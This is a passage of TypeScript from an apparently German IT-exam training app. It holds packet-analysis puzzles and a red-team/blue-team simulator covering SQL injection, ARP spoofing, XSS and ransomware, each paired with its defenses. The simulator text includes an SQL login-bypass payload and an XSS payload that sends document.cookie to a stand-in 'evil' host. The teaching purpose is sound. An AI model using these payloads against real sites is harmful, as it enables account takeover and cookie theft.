        hexBytes: makeHex(['ff','ff','ff','ff','ff','ff','aa','bb','cc','11','22','44','08','06','00','01','08','00','06','04','00','01','c0','a8','0a','2c','c0','a8','0a','fe','00','00']),
        asciiPreview: '..........D..............,....',
        layers: [
          { layerName: 'Layer 2 · Ethernet II', fields: [
            { name: 'Destination MAC', value: 'ff:ff:ff:ff:ff:ff (Broadcast)', explanation: { de: 'ARP fragt immer per Layer-2-Broadcast ins gesamte VLAN.', en: 'ARP sends a Layer-2 broadcast across the VLAN.' }, byteStart: 0, byteEnd: 5 },
            { name: 'EtherType', value: '0x0806 (ARP)', explanation: { de: '0x0806 kennzeichnet ARP.', en: '0x0806 marks ARP frames.' }, byteStart: 12, byteEnd: 13 },
          ]},
          { layerName: 'Layer 2.5 · ARP Request', fields: [
            { name: 'Target IP', value: '192.168.10.254 (0xC0A80AFE)', explanation: { de: 'FEHLER: Es gibt kein Gerät mit .254! Das echte Gateway ist .1 → alle externen Pakete scheitern schon vor dem Senden.', en: 'FAULT: No host owns .254! Real gateway is .1 so external traffic never leaves the PC.' }, byteStart: 26, byteEnd: 29 },
          ]},
        ],
      },
      {
        no: 3, time: '1.1205', src: 'aa:bb:cc:11:22:44', dst: 'ff:ff:ff:ff:ff:ff', protocol: 'ARP', length: 42,
        isAnomaly: true,
        info: '[ARP Retry #2] Who has 192.168.10.254? Tell 192.168.10.44',
        hexBytes: makeHex(['ff','ff','ff','ff','ff','ff','aa','bb','cc','11','22','44','08','06','00','01','08','00','06','04','00','01','c0','a8','0a','2c','c0','a8','0a','fe','00','00']),
        asciiPreview: '..........D..............,....',
        layers: [
          { layerName: 'Layer 2.5 · ARP Retry', fields: [
            { name: 'Status', value: 'Timeout — Zielhost unerreichbar', explanation: { de: 'Wiederholte unbeantwortete ARP-Anfragen sind der 100 %-Beweis für eine falsche Gateway-IP oder toten Router-Port.', en: 'Repeated unanswered ARPs prove wrong gateway IP or dead router link.' }, byteStart: 26, byteEnd: 29 },
          ]},
        ],
      },
    ],
  },
  {
    id: 'syn_flood',
    title: { de: '3. Security-Alarm: TCP SYN-Scan / Flood', en: '3. Security Alert: TCP SYN Scan / Flood' },
    scenarioBrief: {
      de: 'IDS schlägt Alarm auf dem DMZ-Server 172.16.50.10. Ein externer Host klopft im Millisekunden-Takt auf sensible Ports an.',
      en: 'IDS alerted on DMZ host 172.16.50.10 as an external IP probes sensitive ports every millisecond.',
    },
    detectiveTask: {
      de: 'Detektiv-Aufgabe: Finde das Paket, das einen erfolgreichen offenen Port-Treffer auf Port 3389 (RDP!) verrät.',
      en: 'Detective task: Find the packet revealing an accidentally exposed RDP port (3389)!',
    },
    anomalyPacketNo: 4,
    diagnosisExplanation: {
      de: 'Gefahr erkannt! Auf Port 22 gab es ein [RST, ACK] (zu), aber bei Paket #4 antwortet der DMZ-Server auf Port 3389 (RDP) mit [SYN, ACK] — RDP steht offen im Internet und muss sofort per Firewall gesperrt werden!',
      en: 'Critical finding! Port 22 returned [RST, ACK] (closed), but Packet #4 returns [SYN, ACK] on TCP 3389 (RDP) — exposing Remote Desktop to the Internet!',
    },
    packets: [
      {
        no: 1, time: '0.0001', src: '198.51.100.99', dst: '172.16.50.10', protocol: 'TCP', length: 54,
        info: '44901 → 22 [SYN] Seq=0 (Port-Scan Start)',
        hexBytes: makeHex(['00','0c','29','11','22','33','de','ad','be','ef','00','01','08','00','45','00','00','28','c6','33','64','63','ac','10','32','0a','af','65','00','16','00','02']),
        asciiPreview: '..)."3........E..(.3dc..2..e....',
        layers: [{ layerName: 'Layer 4 · TCP Scan', fields: [{ name: 'Dst Port', value: '22 (SSH)', explanation: { de: 'Angreifer testet SSH Port 22 mit einem einzelnen SYN.', en: 'Scanner probes SSH port 22 with a SYN.' }, byteStart: 28, byteEnd: 29 }] }],
      },
      {
        no: 2, time: '0.0004', src: '172.16.50.10', dst: '198.51.100.99', protocol: 'TCP', length: 54,
        info: '22 → 44901 [RST, ACK] (Port 22 geschlossen)',
        hexBytes: makeHex(['de','ad','be','ef','00','01','00','0c','29','11','22','33','08','00','45','00','00','28','ac','10','32','0a','c6','33','64','63','00','16','af','65','00','14']),
        asciiPreview: '........)."3..E..(..2..3dc...e..',
        layers: [{ layerName: 'Layer 4 · TCP', fields: [{ name: 'TCP Flags', value: '0x014 [RST, ACK]', explanation: { de: 'RST bedeutet: Port ist geschlossen — hier sicher.', en: 'RST means the port is closed.' }, byteStart: 30, byteEnd: 31 }] }],
      },
      {
        no: 3, time: '0.0009', src: '198.51.100.99', dst: '172.16.50.10', protocol: 'TCP', length: 54,
        info: '44902 → 3389 [SYN] Seq=0 (RDP Probe!)',
        hexBytes: makeHex(['00','0c','29','11','22','33','de','ad','be','ef','00','01','08','00','45','00','00','28','c6','33','64','63','ac','10','32','0a','af','66','0d','3d','00','02']),
        asciiPreview: '..)."3........E..(.3dc..2..f.=..',
        layers: [{ layerName: 'Layer 4 · TCP Scan', fields: [{ name: 'Dst Port', value: '3389 (0x0D3D · RDP)', explanation: { de: 'Scanner prüft Windows Remote Desktop (Port 3389).', en: 'Scanner probes Windows RDP (port 3389).' }, byteStart: 28, byteEnd: 29 }] }],
      },
      {
        no: 4, time: '0.0012', src: '172.16.50.10', dst: '198.51.100.99', protocol: 'TCP', length: 66,
        isAnomaly: true,
        info: '3389 → 44902 [SYN, ACK] Seq=0 Ack=1 (OFFENER RDP-PORT!)',
        hexBytes: makeHex(['de','ad','be','ef','00','01','00','0c','29','11','22','33','08','00','45','00','00','34','ac','10','32','0a','c6','33','64','63','0d','3d','af','66','00','12']),
        asciiPreview: '........)."3..E..4..2..3dc.=.f..',
        layers: [{ layerName: 'Layer 4 · KRITISCHER BEFUND', fields: [{ name: 'TCP Flags', value: '0x012 [SYN, ACK] auf Port 3389', explanation: { de: 'SYN-ACK beweist: Port 3389 (RDP) ist offen! Sofort per Firewall sperren und nur über VPN erreichbar machen!', en: 'SYN-ACK proves TCP 3389 (RDP) is exposed! Block at firewall and require VPN!' }, byteStart: 26, byteEnd: 31 }] }],
      },
    ],
  },
  {
    id: 'dns_nxdomain',
    title: { de: '4. DNS-Fehler: NXDOMAIN statt Webseite', en: '4. DNS Fault: NXDOMAIN Lookup Failure' },
    scenarioBrief: {
      de: 'Ein Nutzer meldet: „Unser neues ERP-Portal erp.firma.local lädt nicht!“ Ping auf die IP 192.168.10.60 klappt aber problemlos.',
      en: 'User reports erp.firma.local will not load, even though pinging 192.168.10.60 succeeds.',
    },
    detectiveTask: {
      de: 'Detektiv-Aufgabe: Welches Paket beweist, dass der A-Record im DNS-Server fehlt?',
      en: 'Detective task: Click the packet proving the DNS A-Record is missing!',
    },
    anomalyPacketNo: 2,
    diagnosisExplanation: {
      de: 'Richtig! Paket #2 liefert den DNS-Antwortcode NXDOMAIN („Non-Existent Domain“) — auf dem DNS-Server wurde der A-Record erp.firma.local → 192.168.10.60 vergessen!',
      en: 'Correct! Packet #2 returns DNS RCODE NXDOMAIN — the A record for erp.firma.local was never added to the DNS zone!',
    },
    packets: [
      {
        no: 1, time: '0.0000', src: '192.168.10.21', dst: '192.168.10.2', protocol: 'DNS', length: 74,
        info: 'Standard query 0x9b01 A erp.firma.local',
        hexBytes: makeHex(['00','50','56','aa','11','02','aa','bb','cc','11','22','33','08','00','45','00','00','3c','c0','a8','0a','15','c0','a8','0a','02','c1','10','00','35','9b','01']),
        asciiPreview: '.PV......"3..E..<.........5..',
        layers: [{ layerName: 'Layer 7 · DNS Query', fields: [{ name: 'Name', value: 'erp.firma.local (Type A)', explanation: { de: 'Client fragt den internen DNS-Server nach der IP von erp.firma.local.', en: 'Client asks internal DNS for erp.firma.local.' }, byteStart: 28, byteEnd: 31 }] }],
      },
      {
        no: 2, time: '0.0011', src: '192.168.10.2', dst: '192.168.10.21', protocol: 'DNS', length: 74,
        isAnomaly: true,
        info: 'Standard query response 0x9b01 No such name (NXDOMAIN)',
        hexBytes: makeHex(['aa','bb','cc','11','22','33','00','50','56','aa','11','02','08','00','45','00','00','3c','c0','a8','0a','02','c0','a8','0a','15','00','35','c1','10','81','83']),
        asciiPreview: '...."3.PV.....E..<.......5....',
        layers: [{ layerName: 'Layer 7 · DNS Response', fields: [{ name: 'Reply Code (RCODE)', value: '3 — NXDOMAIN (0x8183)', explanation: { de: 'RCODE 3 = Name existiert in dieser Zone nicht! Lösung: A-Record erp → 192.168.10.60 anlegen.', en: 'RCODE 3 = Non-Existent Domain! Fix: add A record erp → 192.168.10.60.' }, byteStart: 30, byteEnd: 31 }] }],
      },
    ],
  },
];

export function filterWiresharkPackets(packets: WiresharkPacket[], filterExpr: string): WiresharkPacket[] {
  const f = filterExpr.trim().toLowerCase();
  if (!f || f === 'all') return packets;
  if (f === 'anomaly' || f === 'error') return packets.filter((p) => Boolean(p.isAnomaly));
  return packets.filter(
    (p) =>
      p.protocol.toLowerCase() === f ||
      p.info.toLowerCase().includes(f) ||
      p.src.toLowerCase().includes(f) ||
      p.dst.toLowerCase().includes(f)
  );
}

// ============================================================================
// 5. ATTACK & DEFENSE SIMULATOR ENGINE (Red-Team vs. Blue-Team)
// ============================================================================

export type AttackScenarioId = 'sqli' | 'arp_spoof' | 'xss' | 'ransomware';

export interface AttackDefenseResult {
  scenarioId: AttackScenarioId;
  defenseEnabled: boolean;
  compromised: boolean;
  executedArtifactLabel: LocalizedText;
  executedArtifactCode: string;
  outcomeBadge: LocalizedText;
  timeline: { step: string; status: 'danger' | 'blocked' | 'safe' }[];
  technicalExplanation: LocalizedText;
  ihkRule: LocalizedText;
}

export interface AttackScenarioMeta {
  id: AttackScenarioId;
  title: LocalizedText;
  payloadLabel: string;
  defenseName: LocalizedText;
  ciaTarget: LocalizedText;
}

export const ATTACK_SCENARIOS: AttackScenarioMeta[] = [
  {
    id: 'sqli',
    title: { de: 'SQL-Injection (Login-Bypass)', en: 'SQL Injection (Login Bypass)' },
    payloadLabel: `' OR '1'='1' --`,
    defenseName: { de: 'Prepared Statements (Parametrisierte Abfragen)', en: 'Prepared Statements (Parameterized Queries)' },
    ciaTarget: { de: 'Vertraulichkeit & Integrität (Datenbank)', en: 'Confidentiality & Integrity (Database)' },
  },
  {
    id: 'arp_spoof',
    title: { de: 'ARP-Spoofing & Man-in-the-Middle', en: 'ARP Spoofing & Man-in-the-Middle' },
    payloadLabel: 'Gratuitous ARP: „192.168.10.1 ist MEINE MAC!“',
    defenseName: { de: 'Dynamic ARP Inspection (DAI) + TLS/HTTPS', en: 'Dynamic ARP Inspection (DAI) + TLS/HTTPS' },
    ciaTarget: { de: 'Vertraulichkeit (LAN-Traffic)', en: 'Confidentiality (LAN Traffic)' },
  },
  {
    id: 'xss',
    title: { de: 'Reflected XSS (Session-Hijacking)', en: 'Reflected XSS (Session Hijacking)' },
    payloadLabel: `<script>fetch('https://evil/?c='+document.cookie)</script>`,
    defenseName: { de: 'Output-Encoding + HttpOnly-Cookie + CSP', en: 'Output Encoding + HttpOnly Cookie + CSP' },
    ciaTarget: { de: 'Vertraulichkeit & Authentizität (Browser)', en: 'Confidentiality & Authenticity (Browser)' },
  },
  {
    id: 'ransomware',
    title: { de: 'Ransomware-Killchain im Firmennetz', en: 'Enterprise Ransomware Killchain' },
    payloadLabel: 'Rechnung_2026.pdf.exe (Phishing + SMB-Ausbreitung)',
    defenseName: { de: 'Least Privilege + Segmentierung + 3-2-1-1-0 Immutable Backup', en: 'Least Privilege + Segmentation + 3-2-1-1-0 Immutable Backup' },
    ciaTarget: { de: 'Verfügbarkeit & Vertraulichkeit (Alle Server)', en: 'Availability & Confidentiality (All Servers)' },
  },
];

export function simulateAttackDefense(
  scenarioId: AttackScenarioId,
  defenseEnabled: boolean
): AttackDefenseResult {
  switch (scenarioId) {
    case 'sqli':
      if (!defenseEnabled) {
        return {
          scenarioId,
          defenseEnabled: false,
          compromised: true,
          executedArtifactLabel: { de: 'Unsichere String-Verkettung im Backend:', en: 'Unsafe SQL String Concatenation:' },
          executedArtifactCode: `SELECT id, role FROM users WHERE user = '' OR '1'='1' --' AND pass = '***';\n→ Rückgabe: 1. Datensatz (admin / SUPERUSER) — Login OHNE Passwort!`,
          outcomeBadge: { de: 'ANGRIFF ERFOLGREICH · Admin-Zugang gekapert!', en: 'ATTACK SUCCEEDED · Admin Account Breached!' },
          timeline: [
            { step: "1. Eingabe ' OR '1'='1' -- wird ungeprüft in SQL geklebt", status: 'danger' },
            { step: '2. -- kommentiert die Passwort-Prüfung komplett aus', status: 'danger' },
            { step: "3. '1'='1' ist immer WAHR → Datenbank loggt Angreifer als Admin ein!", status: 'danger' },
          ],
          technicalExplanation: {
            de: 'Weil Benutzereingabe und SQL-Befehlsstruktur nicht getrennt sind, interpretiert die Datenbank die Eingabe als ausführbaren Code.',
            en: 'Mixing user input directly into SQL lets the attacker alter query structure and bypass authentication.',
          },
          ihkRule: {
            de: 'IHK-Musterlösung gegen SQLi: Immer Prepared Statements (Parameterized Queries) + Prinzip der minimalen DB-Rechte!',
            en: 'IHK Gold Answer: Always use Prepared Statements (Parameterized Queries) + Least Privilege DB accounts!',
          },
        };
      }
      return {
        scenarioId,
        defenseEnabled: true,
        compromised: false,
        executedArtifactLabel: { de: 'Sicheres Prepared Statement (Code & Daten getrennt):', en: 'Safe Prepared Statement (Code & Data Separated):' },
        executedArtifactCode: `PREPARE stmt FROM 'SELECT id, role FROM users WHERE user = ? AND pass_hash = ?';\nBIND ?1 = "' OR '1'='1' --"  (rein als harmloser Textwert!)\n→ Rückgabe: 0 Zeilen — Login abgelehnt!`,
        outcomeBadge: { de: 'ABGEWEHRT · Eingabe als reiner Text entschärft', en: 'DEFENDED · Payload Treated Strictly as Data' },
        timeline: [
          { step: '1. Datenbank kompiliert die SQL-Struktur VORAB mit Platzhaltern (?)', status: 'safe' },
          { step: "2. Eingabe ' OR '1'='1' -- wird nur als Zeichenkette verglichen", status: 'blocked' },
          { step: '3. Kein Benutzer heißt so → Login sauber verweigert!', status: 'safe' },
        ],
        technicalExplanation: {
          de: 'Prepared Statements trennen SQL-Befehl und Parameter auf Protokollebene — Sonderzeichen können die Abfrage nicht mehr verändern.',
          en: 'Prepared Statements separate SQL syntax from bound parameters, making injection structurally impossible.',
        },
        ihkRule: {
          de: 'Merke für AP2: Prepared Statements schützen zuverlässiger als bloßes Wegfiltern einzelner Wörter!',
          en: 'AP2 Rule: Prepared statements are far safer than fragile keyword blacklists!',
        },
      };

    case 'arp_spoof':
      if (!defenseEnabled) {
        return {
          scenarioId,
          defenseEnabled: false,
          compromised: true,
          executedArtifactLabel: { de: 'Vergiftete ARP-Tabelle auf dem Opfer-PC:', en: 'Poisoned Victim ARP Cache:' },
          executedArtifactCode: `192.168.10.1 (Gateway)  →  DE:AD:BE:EF:99:99 (ANGREIFER-MAC!)\nAlle unverschlüsselten HTTP/FTP-Pakete laufen jetzt über den Angreifer-Laptop!`,
          outcomeBadge: { de: 'MITM AKTIV · Passwörter im Klartext mitgeschnitten!', en: 'MITM ACTIVE · Cleartext Credentials Intercepted!' },
          timeline: [
            { step: '1. Angreifer sendet gefälschte ARP-Antworten ohne Anfrage (ARP ist zustandslos!)', status: 'danger' },
            { step: '2. Opfer-PC überschreibt die echte Router-MAC mit der Angreifer-MAC', status: 'danger' },
            { step: '3. Angreifer liest gesamten Traffic mit und leitet ihn unbemerkt weiter', status: 'danger' },
          ],
          technicalExplanation: {
            de: 'ARP besitzt von Haus aus keine Authentifizierung — Clients glauben blind jeder neuen ARP-Reply im selben VLAN.',
            en: 'Classic ARP has no authentication — hosts trust unsolicited ARP replies in the same broadcast domain.',
          },
          ihkRule: {
            de: 'IHK-Abwehr: Dynamic ARP Inspection (DAI) + DHCP Snooping am Managed Switch sowie durchgehendes TLS/HTTPS!',
            en: 'IHK Defense: Dynamic ARP Inspection (DAI) + DHCP Snooping on switches plus end-to-end TLS!',
          },
        };
      }
      return {
        scenarioId,
        defenseEnabled: true,
        compromised: false,
        executedArtifactLabel: { de: 'Managed Switch Log (DAI + DHCP Snooping):', en: 'Managed Switch Log (DAI + DHCP Snooping):' },
        executedArtifactCode: `%SW_DAI-4-DHCP_SNOOPING_DENY: 1 invalid ARP packet dropped on Gi0/14!\nUrsache: MAC DE:AD:BE:EF:99:99 passt nicht zur DHCP-Snooping-Tabelle für 192.168.10.1.`,
        outcomeBadge: { de: 'ABGEWEHRT · Switch verwirft gefälschte ARP-Frames', en: 'DEFENDED · Switch Drops Spoofed ARP Frames' },
        timeline: [
          { step: '1. Switch vergleicht jedes ARP-Frame auf Untrusted-Ports mit der DHCP-Snooping-Tabelle', status: 'safe' },
          { step: '2. Gefälschtes ARP für Gateway .1 wird sofort verworfen (DROP)', status: 'blocked' },
          { step: '3. Selbst bei Sniffing schützt TLS 1.3 alle Nutzdaten Ende-zu-Ende', status: 'safe' },
        ],
        technicalExplanation: {
          de: 'DAI prüft ARP-Pakete auf Layer 2 gegen vertrauenswürdige IP-MAC-Bindings; TLS verhindert zusätzlich jedes Mitlesen.',
          en: 'DAI validates ARP frames against trusted IP-MAC bindings while TLS protects payload confidentiality.',
        },
        ihkRule: {
          de: 'Defense-in-Depth: Layer-2-Härtung (DAI/Port-Security) + Layer-6/7-Verschlüsselung (TLS)!',
          en: 'Defense-in-Depth: Layer-2 hardening (DAI) + Layer-6/7 encryption (TLS)!',
        },
      };

    case 'xss':
      if (!defenseEnabled) {
        return {
          scenarioId,
          defenseEnabled: false,
          compromised: true,
          executedArtifactLabel: { de: 'Ungefilterte HTML-Ausgabe im Browser:', en: 'Unescaped HTML Output in Browser:' },
          executedArtifactCode: `<p>Suchergebnis für: <script>fetch('https://evil/?c='+document.cookie)</script></p>\n→ Browser führt das fremde JavaScript aus und stiehlt das Session-Cookie!`,
          outcomeBadge: { de: 'XSS AUSGELÖST · Session-Cookie gestohlen!', en: 'XSS TRIGGERED · Session Cookie Stolen!' },
          timeline: [
            { step: '1. Opfer klickt manipulierten Link mit <script>-Tag im Suchparameter', status: 'danger' },
            { step: '2. Server schreibt Eingabe 1:1 roh ins HTML zurück', status: 'danger' },
            { step: '3. JavaScript liest document.cookie aus und übernimmt die Sitzung', status: 'danger' },
          ],
          technicalExplanation: {
            de: 'Ohne kontextgerechtes Output-Encoding erkennt der Browser keinen Unterschied zwischen normalem Text und echtem HTML/Script-Code.',
            en: 'Without output encoding, the browser executes attacker-supplied script tags in the site origin.',
          },
          ihkRule: {
            de: 'IHK-Abwehr gegen XSS: Kontextgerechtes Output-Encoding (&lt;script&gt;), HttpOnly-Flag für Session-Cookies und Content-Security-Policy (CSP)!',
            en: 'IHK Defense: Output encoding, HttpOnly session cookies, and Content-Security-Policy (CSP)!',
          },
        };
      }
      return {
        scenarioId,
        defenseEnabled: true,
        compromised: false,
        executedArtifactLabel: { de: 'Sicheres Output-Encoding + Security-Header:', en: 'Safe Output Encoding + Security Headers:' },
        executedArtifactCode: `HTML: &lt;script&gt;...&lt;/script&gt; (harmlos als Text angezeigt)\nSet-Cookie: sid=abc; HttpOnly; Secure; SameSite=Lax\nContent-Security-Policy: script-src 'self'`,
        outcomeBadge: { de: 'ABGEWEHRT · Script unschädlich & Cookie geschützt', en: 'DEFENDED · Script Escaped & Cookie Protected' },
        timeline: [
          { step: '1. < und > werden zu &lt; / &gt; kodiert → Browser rendert nur reinen Text', status: 'safe' },
          { step: '2. CSP blockiert Inline-Scripts und fremde Domains zusätzlich', status: 'blocked' },
          { step: '3. HttpOnly macht Session-Cookies für JavaScript komplett unsichtbar', status: 'safe' },
        ],
        technicalExplanation: {
          de: 'Drei Schutzschichten greifen ineinander: Encoding neutralisiert die Eingabe, CSP blockt fremde Skripte, HttpOnly schützt das Cookie.',
          en: 'Three layers cooperate: encoding neutralizes markup, CSP blocks inline script execution, HttpOnly hides cookies from JS.',
        },
        ihkRule: {
          de: 'Merke: HttpOnly schützt Cookies vor XSS-Diebstahl; SameSite schützt vor CSRF!',
          en: 'Remember: HttpOnly defends cookies from XSS; SameSite helps defend against CSRF!',
        },
      };

    case 'ransomware':
      if (!defenseEnabled) {
        return {
          scenarioId,
          defenseEnabled: false,
          compromised: true,
          executedArtifactLabel: { de: 'Schadensverlauf ohne Segmentierung & mit Admin-Konto:', en: 'Blast Radius Without Segmentation & With Admin Rights:' },
          executedArtifactCode: `09:02 Phishing-Anhang startet mit lokalen Admin-Rechten\n09:04 Schattenkopien (vssadmin) gelöscht + SMB-Shares verschlüsselt\n09:11 Online-NAS-Backup per SMB ebenfalls verschlüsselt → TOTALAUSFALL!`,
          outcomeBadge: { de: 'TOTALAUSFALL · Produktivdaten & Online-Backup verschlüsselt!', en: 'TOTAL OUTAGE · Production & Online Backup Encrypted!' },
          timeline: [
            { step: '1. Mitarbeiter arbeitet mit Admin-Rechten → Malware schaltet Defender aus', status: 'danger' },
            { step: '2. Flaches Firmennetz ohne VLANs → Malware verschlüsselt alle SMB-Server', status: 'danger' },
            { step: '3. Backup hing dauerhaft schreibbar am Netz → kein sauberer Restore möglich!', status: 'danger' },
          ],
          technicalExplanation: {
            de: 'Ransomware sucht gezielt nach Admin-Rechten, offenen SMB-Freigaben und erreichbaren Online-Backups, um Lösegeld zu erzwingen.',
            en: 'Ransomware hunts for admin privileges, flat SMB networks, and writable online backups to force ransom payment.',
          },
          ihkRule: {
            de: 'IHK-Goldstandard: 3-2-1-1-0 Backup-Regel (mind. 1 Kopie OFFLINE / Immutable!), Least Privilege, VLAN-Segmentierung & Patch-Management!',
            en: 'IHK Gold Standard: 3-2-1-1-0 backup (at least 1 OFFLINE/Immutable copy!), Least Privilege, VLAN segmentation, and patching!',
          },
        };
      }
      return {
        scenarioId,
        defenseEnabled: true,
        compromised: false,
        executedArtifactLabel: { de: 'Defense-in-Depth Sicherheitsprotokoll:', en: 'Defense-in-Depth Security Log:' },
        executedArtifactCode: `09:02 Standardkonto (kein Admin!) → Schattenkopien unveränderlich\n09:03 EDR isoliert betroffenen Client im Client-VLAN (Server-VLAN getrennt)\n09:30 Sauberer Restore aus Immutable/Air-Gapped 3-2-1-1-0 Backup (0 Datenverlust!)`,
        outcomeBadge: { de: 'EINGEDÄMMT & GERETTET · Kein Lösegeld nötig!', en: 'CONTAINED & RECOVERED · Zero Ransom Paid!' },
        timeline: [
          { step: '1. Least Privilege verhindert Rechteausweitung und Systemmanipulation', status: 'safe' },
          { step: '2. VLAN/Firewall-Segmentierung & EDR stoppen Lateral Movement sofort', status: 'blocked' },
          { step: '3. Unveränderliches (Immutable) Offline-Backup garantiert 100 % sauberen Restore', status: 'safe' },
        ],
        technicalExplanation: {
          de: 'Selbst wenn ein einzelner Phishing-Klick gelingt, begrenzen fehlende Admin-Rechte, Netz-Segmentierung und ein unveränderliches Backup den Schaden auf 1 Client.',
          en: 'Even if one user clicks a phish, Least Privilege, segmentation, and immutable backups limit impact to a single endpoint.',
        },
        ihkRule: {
          de: 'Wichtig für AP2: RAID schützt NICHT vor Ransomware (verschlüsselte Daten werden sofort gespiegelt) — nur ein Offline/Immutable-Backup rettet!',
          en: 'Critical AP2 Rule: RAID never protects against ransomware — only an offline/immutable backup does!',
        },
      };
  }
}

// ============================================================================
// 6. DETERMINISTIC FEYNMAN SELF-EXPLANATION KEYWORD EVALUATOR (ZERO AI)
// ============================================================================

function normalizeGermanText(input: string): string {
  return input
    .toLowerCase()
    .replace(/ä/g, 'ae')
    .replace(/ö/g, 'oe')
    .replace(/ü/g, 'ue')
    .replace(/ß/g, 'ss')
    .replace(/[^a-z0-9\s./-]/g, ' ');
}

export function evaluateFeynmanNote(
  noteText: string,
  keywords: string[]
): { matched: string[]; missing: string[]; wordCount: number } {
  const cleaned = noteText.trim();
  const wordCount = cleaned ? cleaned.split(/\s+/).length : 0;
  const normalizedNote = normalizeGermanText(cleaned);
  const matched: string[] = [];
  const missing: string[] = [];

  for (const kw of keywords) {
    const normKw = normalizeGermanText(kw).trim();
    if (!normKw) continue;
    if (normalizedNote.includes(normKw)) {
      matched.push(kw);
    } else {
      missing.push(kw);
    }
  }
  return { matched, missing, wordCount };
}
